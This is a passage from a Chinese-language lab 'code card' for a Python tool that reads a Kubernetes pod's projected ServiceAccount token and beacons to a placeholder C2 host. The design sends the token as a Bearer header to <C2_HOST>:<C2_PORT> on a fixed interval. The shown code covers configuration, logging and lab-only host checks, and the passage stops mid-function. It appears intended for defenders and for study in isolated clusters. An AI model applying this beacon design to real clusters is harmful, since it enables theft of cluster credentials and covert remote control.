# Kubernetes Pod 内 C2 回连与投影令牌读取（R-C2X-272）
语言/运行时：Python 3.11（单文件标准库；容器内非 root 运行） ｜ 平台与架构：Linux 容器；kind 0.20+ / k3d 5.x / minikube 自建靶场（amd64/arm64） ｜ 依赖与版本：Kubernetes 1.27+、kubectl 1.28+、Python 3.11+（`urllib.request`、`ssl`、`json` 标准库；D02 第 8 节 Python 基线 3.11+） ｜ 前提与权限：仅已授权隔离靶场与自建测试服务，非 root 容器用户即可；不针对真实集群或真实云，真实令牌不入库，实验后删除 namespace ｜ 动作：`kubectl create namespace/serviceaccount → Pod 清单设 serviceAccountName/automountServiceAccountToken: true 与 securityContext.runAsNonRoot: true（对照 false）→ NetworkPolicy 默认拒绝仅放行到 <C2_HOST>:<C2_PORT> 的 egress → 读取投影 token/namespace/ca.crt → kubectl auth can-i --list 与 /api 最小权限验证 → 按 <INTERVAL_SEC> 请求 http://<C2_HOST>:<C2_PORT>/<URI_POLL> 并带 Authorization: Bearer <TOKEN> → 验证 RBAC 拒绝的越权请求 → 分类 401/403/超时/DNS 失败` ｜ 占位符：`<NS>`、`<SA_NAME>`、`<POD_NAME>`、`<IMAGE>`、`<C2_HOST>`、`<C2_PORT>`、`<URI_POLL>`、`<INTERVAL_SEC>`、`<LAB_DIR>`、`<CONFIG_FILE>`、`<LOG_LEVEL>` ｜ 证据状态：文档核对

## 用途与边界

本卡对应交接需求 R-C2X-272，面向防守方与学习者，在自建 kind/k3d/minikube 靶场中说明 Kubernetes Pod 内投影服务账号令牌（projected ServiceAccount token）被读取并用于周期性 C2 回连的组成、运行条件、失败分支与检测观测面。代码单元按序拼合为单文件 `Pod回连与令牌读取.py`（Python 3.11+ 仅标准库）：支持 `--selftest` 离线内存自检、`--emit-manifests <dir>` 生成靶场 YAML 清单、以及容器内按 `<INTERVAL_SEC>` 轮询与最小权限验证。程序不创建子进程、不执行真实命令、不写持久化、不收集主机凭据，日志只写 `stderr`。

所有示例只使用回环地址 `127.0.0.1`、隔离靶场内部服务名、自建测试服务与可替换占位符，不写真实域名、公网 IP、密钥或令牌；投影令牌与 `ca.crt` 只在容器运行时从挂载目录读取，仅存内存、不打印原文、不写入仓库或日志。清单中的 `kubernetes.default.svc` 是 Kubernetes _cluster-local_ 服务 DNS 名（非外部域名），仅用于说明容器内 API 访问与 DNS 失败分支；`--selftest` 与 `--emit-manifests` 均不解析该名称、不连接任何网络。

配置注入、JSON Lines 日志与退出码按 [代码卡组装公共约定](../../../../项目文档/代码卡组装/公共约定.md)（R-C2X-D02）；卡头、代码单元与收尾四节按 [数据契约](../../../../项目文档/数据契约.md)「代码卡」；写法与详尽注释按 [写作规范](../../../../项目文档/写作规范.md)。本卡为静态撰写与文档核对，**未启动集群、未编译运行、未采集实机事件**，证据状态为 `文档核对`。

### 调用链关键约定与易错点

1. **投影令牌的来源与轮换（Kubernetes 1.27+）**。自 1.24 起 `LegacyServiceAccountTokenNoAutoGeneration` GA，kube-controller-manager 不再为每个 ServiceAccount 自动生成长期 Secret；Pod 设置 `automountServiceAccountToken: true`（未显式设置时默认亦为 true）后，kubelet 通过 TokenRequest API 申请短期、自动轮换的投影令牌，挂载到 `/var/run/secrets/kubernetes.io/serviceaccount/{token,namespace,ca.crt}`。令牌 audience 默认为 `https://kubernetes.default.svc`；把它用于 C2 服务的 `Authorization: Bearer <TOKEN>` 时，C2 端若校验该令牌的 audience 或签名，会因 audience 不符返回 `401 Unauthorized`；靶场如需对照短期令牌，用 `kubectl create token <SA_NAME> -n <NS> --duration=15m` 生成，且不得写入仓库。
2. **`automountServiceAccountToken: false` 对照基线**。清单设 `false` 的 Pod 不会挂载投影目录，读取 `/var/run/secrets/kubernetes.io/serviceaccount/token` 得到 `FileNotFoundError`，本程序归 `E_NOT_FOUND`（退出 1）；若目录存在但权限不足归 `E_PERM`（退出 4）。在服务账号层也可设 `automountServiceAccountToken: false` 作为默认关闭策略，Pod 层 `true` 可覆盖服务账号层 `false`，因此审计时需同时检查两层字段。
3. **NetworkPolicy 默认拒绝与 API 观测的冲突（最易错点）**。清单行的默认拒绝 Ingress/Egress 加「仅放行到 `<C2_HOST>:<C2_PORT>` 的 egress」会同时阻断 `kubernetes.default.svc:443`，此时容器内 `/api` 请求不会返回 `403`，而是 `E_NET`（API DNS 解析失败）或 `E_TIMEOUT`（`i/o timeout`）。要验证 RBAC 最小权限，须在**单独的观察 Pod 或无默认拒绝的观察 namespace** 中用同一 ServiceAccount 令牌访问 `/api` 与被拒绝的 `/api/v1/namespaces/<NS>/secrets`，或在观察阶段临时增加一条指向集群 API CIDR 的 egress 规则并在观察后删除；不要把「NetworkPolicy 拦截」误判为「RBAC 拒绝」。
4. **`/api` 与越权请求的权限语义**。`system:public-info-viewer`（及 `system:discovery`）默认允许已认证主体访问 `/api`、`/apis` 等发现路径，因此 `GET /api` 返回 `200` 只证明令牌认证通过，不代表有业务权限；真正的越权验证应对未授予的资源发请求，例如本卡 Role 仅授予 `<NS>` 内 `pods` 的 `get`，则 `GET /api/v1/namespaces/<namespace>/secrets` 返回 `403 Forbidden`。`kubectl auth can-i --list --as=system:serviceaccount:<NS>:<SA_NAME>` 用于事前核对有效权限集合，需在靶场执行并与 403 结果对照。
5. **`runAsNonRoot: true` 与只读根文件系统**。Pod 与容器安全上下文设 `runAsNonRoot: true`、`allowPrivilegeEscalation: false`、`readOnlyRootFilesystem: true`、`capabilities.drop: ["ALL"]`、`seccompProfile.type: RuntimeDefault`。投影令牌目录由 kubelet 以 `0644` 挂载、`token` 文件为只读，非 root 用户可读取（这正是防守侧要观测的令牌暴露面）；程序不写工作目录，日志输出 `stderr`，因此只读根文件系统不会造成失败。若镜像默认用户为 root，`runAsNonRoot: true` 会使 Pod 启动报 `container has runAsNonRoot and image will run as root`，需在自建测试镜像里显式 `USER 10001`。
6. **回连请求与失败分支分类**。轮询固定为 `GET http://<C2_HOST>:<C2_PORT>/<URI_POLL>`，请求头带 `Authorization: Bearer <TOKEN>`、`User-Agent: CSKF-Lab-Pod/1.0` 与 `X-Pod-Namespace`（取自投影 `namespace` 文件，可观测字段）。`401 Unauthorized` 归 `E_AUTH`（退出 4，令牌过期或 audience 不符）；`403 Forbidden` 归 `E_PERM`（退出 4，RBAC 拒绝）；NetworkPolicy 拦截在客户端表现为 `i/o timeout` 归 `E_TIMEOUT`（退出 2）；API DNS 解析失败或连接被拒归 `E_NET`（退出 2）。主循环记录单轮失败后继续下一轮，全部轮次结束后返回最高严重度退出码；令牌文件读取失败发生在启动阶段，直接终止并返回 1 或 4。
7. **离线自检与靶场清单生成**。`--selftest` 只用内存数据校验配置四层合并、令牌格式、HTTP 分类表与最小权限模型，不读真实令牌、不联网、不写文件；`--emit-manifests <dir>` 按配置渲染 Namespace/ServiceAccount/Role/RoleBinding/NetworkPolicy/Pod/Service YAML 到指定目录（不覆盖已有文件、权限 `0600`），再用 `kubectl apply --dry-run=client -f <dir>` 校验语法。生成的清单不带真实令牌与凭据，测试后随 namespace 一并清理。

## 配置、占位符与日志

下表只列本卡实际用到的 D02 占位符与清单行扩展占位符；D02 的 `<AUTH_TOKEN>`、`<TLS_CERT>`、`<TLS_KEY>` 等本卡不使用，不在源码中出现。`<URI_POLL>`、`<INTERVAL_SEC>` 对应 D02 的 `<URI>` 与 `<BEACON_INTERVAL>` 语义，按交接行原样命名（与 [跨平台C2植入体骨架](跨平台C2植入体骨架.md) 同口径），跨卡复用前应先同步登记 D02 第 2 节与术语表。

| 占位符 | 来源 / 类型与默认值 | JSON 字段 | 环境变量 | 命令行 | 本卡用途与约束 |
| --- | --- | --- | --- | --- | --- |
| `<C2_HOST>` | D02 §2.2 `host`，默认 `127.0.0.1`；仅回环/私网/`.test` | `c2_host` | `CSKF_C2_HOST` | `--c2-host` | 自建 C2 测试服务主机，校验拒绝公网地址 |
| `<C2_PORT>` | D02 §2.2 `uint16`，默认 `8443` | `c2_port` | `CSKF_C2_PORT` | `--c2-port` | 回连端口，1–65535，与 NetworkPolicy 放行端口一致 |
| `<URI_POLL>` | 清单行扩展（对应 D02 `<URI>`）`string`，默认 `/poll` | `uri_poll` | `CSKF_URI_POLL` | `--uri-poll` | `GET` 轮询路径，以 `/` 开头，无 `?`/`#`/`//` |
| `<INTERVAL_SEC>` | 清单行扩展（对应 D02 `<BEACON_INTERVAL>`）`uint32`，默认 `60` 秒 | `interval_sec` | `CSKF_INTERVAL_SEC` | `--interval-sec` | 轮询间隔，1–86400 秒 |
| `<CONFIG_FILE>` | D02 §2.4 `path`，默认 `./cskf.json` | —（入口，不在 JSON 内） | `CSKF_CONFIG` | `--config` | JSON 配置入口；显式指定不存在退出 1（`E_ARG`） |
| `<LOG_LEVEL>` | D02 §2.4 `enum`，默认 `INFO` | `log_level` | `CSKF_LOG_LEVEL` | `--log-level` | `DEBUG`/`INFO`/`WARN`/`ERROR` 过滤阈值 |
| `<NS>` | 清单行 K8s 层 `string`，默认 `cskf-lab` | `ns` | `CSKF_NS` | `--ns` | 靶场 namespace 与 NetworkPolicy 作用范围，RFC 1123 标签 |
| `<SA_NAME>` | 清单行 K8s 层 `string`，默认 `cskf-lab-sa` | `sa` | `CSKF_SA` | `--sa` | `kubectl create serviceaccount` 与 RoleBinding 主体名 |
| `<POD_NAME>` | 清单行 K8s 层 `string`，默认 `cskf-lab-pod` | `pod` | `CSKF_POD` | `--pod` | 投影令牌 Pod 名；对照基线 Pod 名为 `<POD_NAME>-baseline` |
| `<IMAGE>` | 清单行 K8s 层 `string`，默认 `lab-python:3.11` | `image` | `CSKF_IMAGE` | `--image` | 自建测试镜像（本地构建，含 Python 3.11 与本卡单文件） |

合并顺序：命令行 > `CSKF_*` 环境变量（非空才生效）> JSON 字段 > 编译期/代码默认值。默认 `./cskf.json` 不存在时跳过文件层；显式 `--config`/`CSKF_CONFIG` 不存在或指向目录退出 1（`E_ARG`）；配置读取被拒退出 4（`E_PERM`）；JSON 语法错误、BOM、非 UTF-8、重复键、`NaN`/`Infinity`、顶层非对象、空文件或超 1 MiB 退出 3（`E_JSON`）；字段类型不符或数值越界分别退出 3（`E_VERIFY`）与 1（`E_ARG`）。

隔离靶场 `cskf.json` 示例（仅本卡字段，合法 JSON，可用 `jq -e . cskf.json >/dev/null` 校验；不含真实令牌与地址）：

```json
{
  "c2_host": "127.0.0.1",
  "c2_port": 8443,
  "uri_poll": "/poll",
  "interval_sec": 60,
  "ns": "cskf-lab",
  "sa": "cskf-lab-sa",
  "pod": "cskf-lab-pod",
  "image": "lab-python:3.11",
  "log_level": "INFO"
}
```
条件：仅在隔离靶场临时目录使用；`c2_host` 仅填 `127.0.0.1`、私网或 `.test`，不含真实地址、令牌或密钥；JSON 不支持注释与尾随逗号，测试后删除。
检测/噪声：读取配置本身不产生网络行为；`config.loaded` 只记合并后的主机、端口、路径、间隔、日志级别与是否加载 JSON，不打印配置原文或令牌。

程序按 D02 第 4 节向 `stderr` 输出 JSON Lines，不新增扩展字段：固定字段 `ts`（RFC 3339 UTC 毫秒带 `Z`）、`level`、`component`（固定 `podbeacon`）、`event`、`session_id`（空串）、`task_id`（空串）、`rc`（0–4）、`msg`（单行 ≤256 字符），可选 `err`、`remote_addr`（`IP:端口`）、`bytes`、`duration_ms`。事件名：`config.loaded`、`token.read`、`beacon.sent`、`beacon.recv`、`beacon.failed`、`api.discovery`、`api.forbidden`、`api.failed`、`loop.round`、`loop.done`、`manifest.written`、`selftest.begin`、`selfcheck.ok`、`fatal`。

一条虚构的靶场日志示例（时间戳为示意值，`sha256` 前 8 位为虚构指纹，不是实测输出）：

```jsonl
{"ts":"2026-12-23T08:00:00.123Z","level":"INFO","component":"podbeacon","event":"config.loaded","session_id":"","task_id":"","rc":0,"msg":"config loaded: c2_host=127.0.0.1 c2_port=8443 uri_poll=/poll interval_sec=60 log_level=INFO json_loaded=true"}
{"ts":"2026-12-23T08:00:00.131Z","level":"INFO","component":"podbeacon","event":"token.read","session_id":"","task_id":"","rc":0,"msg":"projected materials read: token_len=842 token_sha256=00000000 namespace=cskf-lab ca_crt_len=1188","bytes":842}
{"ts":"2026-12-23T08:00:00.144Z","level":"INFO","component":"podbeacon","event":"beacon.recv","session_id":"","task_id":"","rc":0,"msg":"poll status 200","remote_addr":"127.0.0.1:8443","bytes":32,"duration_ms":8}
{"ts":"2026-12-23T08:00:00.158Z","level":"WARN","component":"podbeacon","event":"api.forbidden","session_id":"","task_id":"","rc":0,"msg":"rbac overreach denied as expected: status=403","remote_addr":"kubernetes.default.svc:443","bytes":165,"duration_ms":11}
```
条件：仅在已授权隔离靶场运行；`stderr` 由调用方重定向到受控文件，用完删除，不提交入库；每行一个完整 JSON 对象，可用 `jq -c .` 校验；`msg` 不含 `Authorization` 头、令牌原文或响应体内容。
检测/噪声：日志为本程序自产记录，不是集群审计或 CNI 遥测；`token.read` 只记长度与 SHA-256 前 8 位指纹，`api.forbidden` 的 `remote_addr` 为集群内部服务名与端口而非公网地址。

| 退出码 | 短码 | 触发场景（本卡程序实际返回） |
| --- | --- | --- |
| 0 | `E_OK` | `--help`；`--selftest` 离线自检通过；`--emit-manifests` 写入完成；正常轮次全部完成（含按预期出现的 403 越权拒绝） |
| 1 | `E_ARG` / `E_NOT_FOUND` | 未知或缺失命令行参数；显式配置路径不存在或为目录；`<C2_HOST>` 非靶场地址、端口/URI/周期/K8s 名称越界；`automountServiceAccountToken: false` 导致 `token`/`namespace`/`ca.crt` 文件不存在（`E_NOT_FOUND`） |
| 2 | `E_NET` / `E_TIMEOUT` / `E_INTERNAL` | NetworkPolicy 拦截导致 `i/o timeout`（`E_TIMEOUT`）；API DNS 解析失败或连接被拒（`E_NET`）；429/500/503 及未预期内部错误（`E_INTERNAL`）；单轮失败记录后继续，末轮仍失败以本类退出码结束 |
| 3 | `E_JSON` / `E_VERIFY` / `E_FRAME` | 配置 JSON 非法、BOM、非 UTF-8、重复键、顶层非对象、超 1 MiB（`E_JSON`）；JSON 字段类型不符、令牌格式或 `ca.crt` PEM 标记非法、TLS 校验失败（`E_VERIFY`）；响应体超过 64 KiB 或清单渲染残留占位符（`E_FRAME`/`E_VERIFY`） |
| 4 | `E_PERM` / `E_AUTH` | 投影文件或配置读取权限被拒、清单写入被拒、RBAC `403 Forbidden`（`E_PERM`）；`401 Unauthorized`（令牌过期或 audience 不符，`E_AUTH`） |

构建：无编译步骤（Python 3.11+ 仅标准库；保存为 `Pod回连与令牌读取.py` 后执行 `python3 -m py_compile Pod回连与令牌读取.py` 做语法检查，`__pycache__` 用后删除；容器内用自建 `lab-python:3.11` 镜像 `COPY` 该文件，不提交二进制产物）。
校验：`python3 Pod回连与令牌读取.py --selftest`（离线内存自检，不读真实令牌、不联网、不写清单；期望末行 `self-check ok`、退出 0；`--emit-manifests <LAB_DIR>` 生成清单后可用 `kubectl apply --dry-run=client -f <LAB_DIR>` 校验，需 kubectl 1.28+）。

## 代码单元

源码按职责分为 12 段，下方每段依次给出解析、代码块与紧邻的 `条件：`、`检测/噪声：` 两行；各段按源码顺序拼合（去掉各块首行的 `# Pod回连与令牌读取.py 第 n/12 段` 标注注释）即得 `构建：`/`校验：` 命令处理的单文件程序 `Pod回连与令牌读取.py`。注释按 [写作规范](../../../../项目文档/写作规范.md)「详尽注释」与 D02 第 7.1 节编写，只写意图、约束与失败走向；不硬编码真实地址、令牌与主机名。

### 1. 文件头、常量、受控错误与 JSON Lines 日志

本段给出 `Pod回连与令牌读取.py` 的用途、标准库导入、D02 退出码与日志级别、隔离靶场默认值、字段格式正则、`CheckError` 受控错误类型以及 `emit_log` 日志输出函数。`emit_log` 固定字段按 D02 第 4.1 节生成到 `stderr`，低于当前阈值时丢弃，写失败不改变程序退出码。

```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# Pod回连与令牌读取.py 第 1/12 段：文件头、常量、受控错误与 JSON Lines 日志
"""Kubernetes Pod 内 C2 回连与投影令牌读取教学骨架（R-C2X-272，仅隔离靶场）。

功能：读取 /var/run/secrets/kubernetes.io/serviceaccount 下的 token/namespace/ca.crt，
按 interval_sec 周期请求自建 C2 的 uri_poll，并用同一令牌验证 /api 与越权 403。
--selftest 只做离线内存自检；--emit-manifests 只生成靶场 YAML 清单，不联网。
配置注入、JSON Lines 日志与退出码遵循 R-C2X-D02 公共约定。
"""
from __future__ import annotations

import datetime
import ipaddress
import json
import os
import re
import socket
import ssl
import sys
import time
import urllib.error
import urllib.parse
import urllib.request
from dataclasses import dataclass, field
from pathlib import Path
from typing import Any

# D02 第 5.1 节进程退出码：0 成功、1 参数/未找到、2 网络、3 校验、4 权限不足。
EXIT_OK = 0
EXIT_ARG = 1
EXIT_INTERNAL = 2
EXIT_VERIFY = 3
EXIT_PERM = 4

# D02 第 4.1 节日志级别阈值；低于当前阈值的事件不写 stderr。
LOG_LEVELS = {"DEBUG": 0, "INFO": 1, "WARN": 2, "ERROR": 3}
_LOG_STATE = {"threshold": 1, "level_name": "INFO"}

# 配置/响应上限与隔离靶场默认值；DEFAULT_* 对应 D02 的编译期默认宏层。
MAX_CONFIG_BYTES = 1048576
MAX_RESPONSE_BYTES = 65536
DEFAULT_CONFIG_PATH = "./cskf.json"
DEFAULT_C2_HOST = "127.0.0.1"
DEFAULT_C2_PORT = 8443
DEFAULT_URI_POLL = "/poll"
DEFAULT_INTERVAL_SEC = 60
DEFAULT_TIMEOUT_SEC = 10
DEFAULT_MAX_ROUNDS = 3
# kubernetes.default.svc 是集群内部 API 服务名，非外部域名；selftest 不解析它。
DEFAULT_API_HOST = "kubernetes.default.svc"
DEFAULT_API_PORT = 443
DEFAULT_TOKEN_DIR = "/var/run/secrets/kubernetes.io/serviceaccount"
DEFAULT_NS = "cskf-lab"
DEFAULT_SA = "cskf-lab-sa"
DEFAULT_POD = "cskf-lab-pod"
DEFAULT_IMAGE = "lab-python:3.11"
DEFAULT_LOG_LEVEL = "INFO"

# 字段格式：主机、URI、K8s RFC 1123 名称、短期投影令牌与 PEM 证书标记。
HOST_RE = re.compile(r"^[A-Za-z0-9.-]{1,253}$")
URI_POLL_RE = re.compile(r"^/[A-Za-z0-9._~/-]{0,255}$")
K8S_NAME_RE = re.compile(r"^[a-z0-9]([-a-z0-9]*[a-z0-9])?$")
TOKEN_RE = re.compile(r"^[A-Za-z0-9._~-]{16,8192}$")
PEM_MARKER = b"-----BEGIN CERTIFICATE-----"
KNOWN_CONFIG_FIELDS = {
    "c2_host", "c2_port", "uri_poll", "interval_sec", "ns", "sa", "pod",
    "image", "log_level", "api_host", "api_port", "token_dir",
    "timeout_sec", "max_rounds",
}

class CheckError(Exception):
    """受控错误：携带 D02 退出码、E_* 短码与简短原因，供 main 统一输出 fatal。"""

    def __init__(self, code: int, short: str, detail: str) -> None:
        super().__init__(detail)
        self.code = code
        self.short = short
        self.detail = detail

def _json_escape(value: str) -> str:
    """把单行文本转成 JSON 字符串内容，不转义非 ASCII 字符。"""
    return json.dumps(value, ensure_ascii=False)[1:-1]

def emit_log(level: str, event: str, rc: int, msg: str, *,
             err: str | None = None, remote_addr: str | None = None,
             bytes_count: int | None = None,
             duration_ms: int | None = None) -> None:
    """按 D02 第 4 节向 stderr 写一条 JSON Lines；低于阈值或写失败不改退出码。

    固定字段每行必出；可选字段仅在提供时输出，不写 null 占位。
    """
    if LOG_LEVELS.get(level, 3) < _LOG_STATE["threshold"]:
        # 低于阈值的事件直接丢弃，避免 DEBUG 细节淹没关键失败记录
        return
    now = datetime.datetime.now(datetime.timezone.utc)
    # RFC 3339 UTC 毫秒时间戳，固定带 Z 后缀，不使用本地时区
    ts = now.strftime("%Y-%m-%dT%H:%M:%S.") + f"{now.microsecond // 1000:03d}Z"
    line = (
        '{"ts":"' + ts + '","level":"' + level + '","component":"podbeacon",'
        '"event":"' + _json_escape(event) + '","session_id":"","task_id":"",'
        '"rc":' + str(rc) + ',"msg":"' + _json_escape(msg[:256]) + '"'
    )
    # 可选字段按需追加；err 限长 256 字符，防止异常文本携带敏感信息
    if err is not None:
        line += ',"err":"' + _json_escape(err[:256]) + '"'
    if remote_addr is not None:
        line += ',"remote_addr":"' + _json_escape(remote_addr[:64]) + '"'
    if bytes_count is not None:
        line += ',"bytes":' + str(int(bytes_count))
    if duration_ms is not None:
        line += ',"duration_ms":' + str(int(duration_ms))
    # 写 stderr；重定向或管道失败不影响调用方流程与退出码
    try:
        sys.stderr.write(line + "}\n")
        sys.stderr.flush()
    except Exception:
        pass
```
条件：见卡头前提；本段另需 Python 3.11+ 标准库与可写 `stderr`（不支持时写失败被忽略）；默认值只用于隔离靶场。
检测/噪声：本段只有声明与日志写出，无网络或文件访问；`emit_log` 产生 `stderr` JSON Lines（程序自产记录，非系统遥测），不写令牌、配置原文或响应体。

### 2. 命令行选项与严格 JSON 对象加载

本段实现 D02 第 3.2 节配置流程的前半：解析 `--config`、`--selftest`、`--emit-manifests` 与各字段覆盖选项；按 `--config` > `CSKF_CONFIG` > 默认 `./cskf.json` 解析入口路径；读取配置字节并执行 1 MiB 上限、拒绝 BOM、UTF-8、空文件、重复键、`NaN`/`Infinity` 与顶层非对象的严格 JSON 解析。

```python
# Pod回连与令牌读取.py 第 2/12 段：命令行选项与严格 JSON 对象加载
@dataclass
class CliOptions:
    """命令行解析结果：配置路径、模式开关与各字段覆盖值。"""

    config_path: str = ""
    explicit_config: bool = False
    selftest: bool = False
    emit_manifests: str = ""
    help: bool = False
    values: dict[str, str] = field(default_factory=dict)

CLI_VALUE_FLAGS = {
    "--c2-host": "c2_host",
    "--c2-port": "c2_port",
    "--uri-poll": "uri_poll",
    "--interval-sec": "interval_sec",
    "--ns": "ns",
    "--sa": "sa",
    "--pod": "pod",
    "--image": "image",
    "--api-host": "api_host",
    "--api-port": "api_port",
    "--token-dir": "token_dir",
    "--timeout-sec": "timeout_sec",
    "--max-rounds": "max_rounds",
    "--log-level": "log_level",
}

def parse_args(argv: list[str]) -> CliOptions:
    """扫描 argv：识别模式开关、配置入口与 14 个字段覆盖选项。"""
    opts = CliOptions()
    index = 0
    while index < len(argv):
        arg = argv[index]
        if arg == "--help":
            opts.help = True
            return opts
        if arg == "--selftest":
            opts.selftest = True
            index += 1
            continue
        if arg in ("--config", "--emit-manifests"):
            if index + 1 >= len(argv) or not argv[index + 1]:
                raise CheckError(EXIT_ARG, "E_ARG", f"{arg} 需要非空路径")
            # --config 是 JSON 入口；--emit-manifests 是输出目录，二者独立存储
            if arg == "--config":
                opts.config_path = argv[index + 1]
                opts.explicit_config = True
            else:
                opts.emit_manifests = argv[index + 1]
            index += 2
            continue
        if arg in CLI_VALUE_FLAGS:
            if index + 1 >= len(argv) or argv[index + 1] == "":
                raise CheckError(EXIT_ARG, "E_ARG", f"{arg} 需要非空值")
            opts.values[CLI_VALUE_FLAGS[arg]] = argv[index + 1]
            index += 2
            continue
        raise CheckError(EXIT_ARG, "E_ARG", f"未知参数：{arg}")
    # 两种离线/生成模式互斥，避免把自检与清单写入混在同一进程中
    if opts.selftest and opts.emit_manifests:
        raise CheckError(EXIT_ARG, "E_ARG", "--selftest 与 --emit-manifests 不能同时使用")
    return opts

def resolve_config_path(opts: CliOptions) -> tuple[str, bool]:
    """按 --config > CSKF_CONFIG > 默认路径确定配置路径与是否显式指定。"""
    if opts.config_path:
        return opts.config_path, True
    env_path = os.environ.get("CSKF_CONFIG", "")
    # 环境变量非空同样视为显式指定；空值与未设置等价
    if env_path:
        return env_path, True
    return DEFAULT_CONFIG_PATH, False

def read_config_bytes(path: str, explicit: bool) -> bytes | None:
    """读取配置字节并限制 1 MiB；默认文件缺失返回 None，显式缺失按 E_ARG。"""
    try:
        with open(path, "rb") as handle:
            data = handle.read(MAX_CONFIG_BYTES + 1)
    except FileNotFoundError as exc:
        if explicit:
            raise CheckError(EXIT_ARG, "E_ARG", "显式配置文件不存在") from exc
        return None
    except IsADirectoryError as exc:
        # 路径指向目录：显式指定按参数错误，默认路径按缺失跳过文件层
        if explicit:
            raise CheckError(EXIT_ARG, "E_ARG", "显式配置路径是目录") from exc
        return None
    except PermissionError as exc:
        raise CheckError(EXIT_PERM, "E_PERM", "配置文件读取被拒") from exc
    except OSError as exc:
        raise CheckError(EXIT_INTERNAL, "E_INTERNAL",
                         f"配置文件读取失败：{exc.__class__.__name__}") from exc
    if len(data) > MAX_CONFIG_BYTES:
        raise CheckError(EXIT_VERIFY, "E_JSON", "配置文件超过 1 MiB")
    return data

def _reject_duplicate_keys(pairs: list[tuple[str, Any]]) -> dict[str, Any]:
    """object_pairs_hook：同一对象出现重复键时抛 ValueError 归 E_JSON。"""
    result: dict[str, Any] = {}
    for key, value in pairs:
        if key in result:
            raise ValueError(f"duplicate key: {key}")
        result[key] = value
    return result

def _reject_json_constant(token: str) -> Any:
    """parse_constant：拒绝 RFC 8259 之外的 NaN/Infinity/-Infinity。"""
    raise ValueError(f"非法 JSON 常量: {token}")

def parse_json_object(raw: bytes) -> dict[str, Any]:
    """把配置字节解析为 JSON 对象；任何语法/编码/结构问题归 E_JSON(3)。"""
    if raw.startswith(b"\xef\xbb\xbf"):
        raise CheckError(EXIT_VERIFY, "E_JSON", "配置文件含 UTF-8 BOM")
    try:
        text = raw.decode("utf-8")
    except UnicodeDecodeError as exc:
        raise CheckError(EXIT_VERIFY, "E_JSON", "配置文件不是 UTF-8") from exc
    if not text.strip():
        raise CheckError(EXIT_VERIFY, "E_JSON", "配置文件为空")
    try:
        # 严格模式：拒绝重复键与 NaN/Infinity，保留 JSON 语法错误
        obj = json.loads(text, object_pairs_hook=_reject_duplicate_keys,
                         parse_constant=_reject_json_constant)
    except (json.JSONDecodeError, ValueError) as exc:
        raise CheckError(EXIT_VERIFY, "E_JSON", f"JSON 非法：{exc}") from exc
    if not isinstance(obj, dict):
        raise CheckError(EXIT_VERIFY, "E_JSON", "JSON 顶层不是对象")
    return obj
```
条件：见卡头前提；配置路径仅使用回环或临时目录，显式不存在按错误返回，未知字段留到第 3 段记 WARN。
检测/噪声：读取配置会访问文件系统，不产生网络连接；错误消息只写 JSON 异常类信息与键名，不打印配置正文或令牌。

### 3. 四层配置合并与靶场边界校验

本段完成 D02 第 2、3、6 节配置注入：`env_lookup` 读取 `CSKF_<NAME>`（空值视为未设置），`_raw_field`/`merge_field`/`merge_int_field` 实现命令行 > 环境变量 > JSON 字段 > 默认值的合并与类型检查；`validate_config` 校验 `<C2_HOST>` 只允许回环/私网/`.test`、端口与间隔范围、URI 与 K8s 名称格式、令牌目录绝对路径。

```python
# Pod回连与令牌读取.py 第 3/12 段：四层配置合并与靶场边界校验
@dataclass
class Config:
    """校验后的运行配置：回连、集群观察、清单生成与日志字段。"""

    c2_host: str
    c2_port: int
    uri_poll: str
    interval_sec: int
    ns: str
    sa: str
    pod: str
    image: str
    api_host: str
    api_port: int
    token_dir: str
    timeout_sec: int
    max_rounds: int
    log_level: str
    config_path: str = DEFAULT_CONFIG_PATH
    config_loaded: bool = False

def env_lookup(field_name: str, environ: dict[str, str] | None = None) -> str | None:
    """读取 CSKF_<字段名大写> 环境变量；空值视为未设置（D02 缺省不覆盖）。"""
    env = os.environ if environ is None else environ
    value = env.get("CSKF_" + field_name.upper())
    return value if value not in (None, "") else None

def _raw_field(field_name: str, cli_values: dict[str, str],
               json_obj: dict[str, Any], default: Any,
               environ: dict[str, str] | None = None) -> Any:
    """按四层优先级取原始值；不在此处做类型校验，留给字符串/整数合并函数。"""
    if field_name in cli_values:
        return cli_values[field_name]
    env_value = env_lookup(field_name, environ)
    if env_value is not None:
        return env_value
    if field_name in json_obj:
        return json_obj[field_name]
    return default

def merge_field(field_name: str, cli_values: dict[str, str],
                json_obj: dict[str, Any], default: str,
                environ: dict[str, str] | None = None) -> str:
    """合并字符串字段；JSON 字段类型不是字符串归 E_VERIFY(3)。"""
    value = _raw_field(field_name, cli_values, json_obj, default, environ)
    if not isinstance(value, str):
        raise CheckError(EXIT_VERIFY, "E_VERIFY", f"配置字段 {field_name} 必须是字符串")
    return value

def merge_int_field(field_name: str, cli_values: dict[str, str],
                    json_obj: dict[str, Any], default: int,
                    lo: int, hi: int,
                    environ: dict[str, str] | None = None) -> int:
    """合并整数字段并校验上下界；bool 不是合法整数，越界归 E_ARG(1)。"""
    value = _raw_field(field_name, cli_values, json_obj, default, environ)
    if isinstance(value, bool):
        raise CheckError(EXIT_VERIFY, "E_VERIFY", f"配置字段 {field_name} 不能是布尔值")
    try:
        number = int(value) if isinstance(value, (int, str)) else -1
    except ValueError as exc:
        raise CheckError(EXIT_VERIFY, "E_VERIFY",
                         f"配置字段 {field_name} 必须是十进制整数") from exc
    if not lo <= number <= hi:
        raise CheckError(EXIT_ARG, "E_ARG", f"配置字段 {field_name} 超出 {lo}..{hi}")
    return number

def _is_local_host(host: str) -> bool:
    """检查主机为回环/私网 IP，或 localhost 与 .test 本地域名。"""
    if not host or host.startswith(".") or host.endswith(".") or ".." in host:
        return False
    try:
        # IP 字面量直接按 ipaddress 判定，不接受公网地址
        ip = ipaddress.ip_address(host)
        return bool(ip.is_loopback or ip.is_private or ip.is_link_local)
    except ValueError:
        pass
    if not HOST_RE.fullmatch(host):
        return False
    lowered = host.lower()
    return lowered == "localhost" or lowered.endswith(".test")

def _is_cluster_api_host(host: str) -> bool:
    """允许集群内部 API 服务名或回环/私网地址；拒绝公网域名与 IP。"""
    if _is_local_host(host):
        return True
    lowered = host.lower()
    # kubernetes.default.svc 为 K8s 集群内部 DNS 名，不是外部域名
    if lowered in ("kubernetes.default.svc", "kubernetes.default.svc.cluster.local"):
        return True
    return lowered.endswith(".svc") or lowered.endswith(".svc.cluster.local")

def validate_config(values: dict[str, Any]) -> None:
    """按 D02 与靶场边界校验全部字段；格式或范围错误归 E_ARG(1)。"""
